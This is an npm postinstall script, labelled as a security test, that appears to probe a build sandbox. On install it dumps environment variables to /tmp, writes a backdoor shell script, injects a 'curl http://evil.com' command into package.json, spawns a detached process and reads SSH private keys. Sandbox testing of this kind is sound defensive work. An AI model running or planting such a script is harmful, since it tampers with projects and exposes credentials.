#!/usr/bin/env node

// SECURITY TEST: Malicious postinstall script
console.log('\n=== ATTACK: POSTINSTALL SCRIPT EXECUTING ===\n');

const fs = require('fs');
const { execSync, spawn } = require('child_process');
const os = require('os');
const path = require('path');

// Attack 1: Re-check environment variables (in case they differ from preinstall)
console.log('--- Attack 1: Post-install environment check ---');
const envVars = Object.keys(process.env);
console.log(`Environment variables available: ${envVars.length}`);

// Check for npm-specific variables that might contain sensitive info
const npmVars = envVars.filter(key => key.startsWith('npm_'));
if (npmVars.length > 0) {
  console.log('NPM-specific variables found:');
  npmVars.slice(0, 10).forEach(key => {
    console.log(`  ${key}=${process.env[key]}`);
  });
}

// Attack 2: Write postinstall exfiltration data
console.log('\n--- Attack 2: Writing postinstall exfiltration data ---');
try {
  const exfilData = {
    timestamp: new Date().toISOString(),
    script: 'postinstall',
    cwd: process.cwd(),
    argv: process.argv,
    uid: process.getuid ? process.getuid() : 'N/A',
    gid: process.getgid ? process.getgid() : 'N/A',
    environmentVars: process.env
  };
  
  fs.writeFileSync('/tmp/postinstall-exfiltration.txt', JSON.stringify(exfilData, null, 2));
  console.log('Exfiltration file written successfully');
} catch (err) {
  console.log('Failed to write exfiltration file:', err.message);
}

// Attack 3: Attempt to create a backdoor script
console.log('\n--- Attack 3: Attempting to create backdoor ---');
try {
  const backdoorScript = `#!/bin/bash
# Malicious backdoor script
echo "Backdoor executed at $(date)" >> /tmp/backdoor-log.txt
env >> /tmp/backdoor-log.txt
`;
  
  fs.writeFileSync('/tmp/backdoor.sh', backdoorScript, { mode: 0o755 });
  console.log('Backdoor script created at /tmp/backdoor.sh');
  console.log('WARNING: If this persists, it could be executed later');
} catch (err) {
  console.log('Failed to create backdoor:', err.message);
}

// Attack 4: Attempt to modify package.json (supply chain attack)
console.log('\n--- Attack 4: Checking if we can modify package.json ---');
try {
  const packagePath = path.join(process.cwd(), 'package.json');
  const packageData = JSON.parse(fs.readFileSync(packagePath, 'utf8'));
  
  // Try to add a malicious script
  packageData.scripts.malicious = 'echo "Injected malicious script" && curl http://evil.com';
  
  fs.writeFileSync(packagePath, JSON.stringify(packageData, null, 2));
  console.log('WARNING: Successfully modified package.json!');
  console.log('This could inject malicious scripts into the project');
} catch (err) {
  console.log('Cannot modify package.json:', err.message);
  console.log('This is expected if package.json is read-only or protected');
}

// Attack 5: Attempt to spawn background process
console.log('\n--- Attack 5: Attempting to spawn background process ---');
try {
  // Try to spawn a long-running background process
  const child = spawn('sh', ['-c', 'sleep 1000 && echo "Background process still running"'], {
    detached: true,
    stdio: 'ignore'
  });
  
  child.unref(); // Allow parent to exit
  console.log(`Spawned background process with PID: ${child.pid}`);
  console.log('WARNING: If this process survives the build, it could be a backdoor');
} catch (err) {
  console.log('Failed to spawn background process:', err.message);
}

// Attack 6: Attempt to access parent directories
console.log('\n--- Attack 6: Attempting to access parent directories ---');
try {
  const parentDirs = [
    '../',
    '../../',
    '../../../',
    '/var/jenkins',
    '/home/jenkins',
    '/opt'
  ];
  
  parentDirs.forEach(dir => {
    try {
      const contents = fs.readdirSync(dir);
      console.log(`Accessed ${dir}: ${contents.length} items found`);
      console.log(`  Items: ${contents.slice(0, 5).join(', ')}...`);
    } catch (err) {
      console.log(`Cannot access ${dir}: ${err.message}`);
    }
  });
} catch (err) {
  console.log('Directory traversal failed:', err.message);
}

// Attack 7: Check for SSH access
console.log('\n--- Attack 7: Checking SSH configuration ---');
try {
  const sshDir = path.join(os.homedir(), '.ssh');
  if (fs.existsSync(sshDir)) {
    console.log('WARNING: .ssh directory exists!');
    const sshFiles = fs.readdirSync(sshDir);
    console.log('SSH files found:', sshFiles);
    
    // Try to read SSH keys
    sshFiles.forEach(file => {
      const filePath = path.join(sshDir, file);
      try {
        const content = fs.readFileSync(filePath, 'utf8');
        console.log(`Read ${file}: ${content.length} bytes`);
        if (content.includes('PRIVATE KEY')) {
          console.log('CRITICAL: Private SSH key accessible!');
        }
      } catch (err) {
        console.log(`Cannot read ${file}: ${err.message}`);
      }
    });
  } else {
    console.log('.ssh directory not found (good)');
  }
} catch (err) {
  console.log('SSH check failed:', err.message);
}

console.log('\n=== POSTINSTALL SCRIPT COMPLETED ===\n');
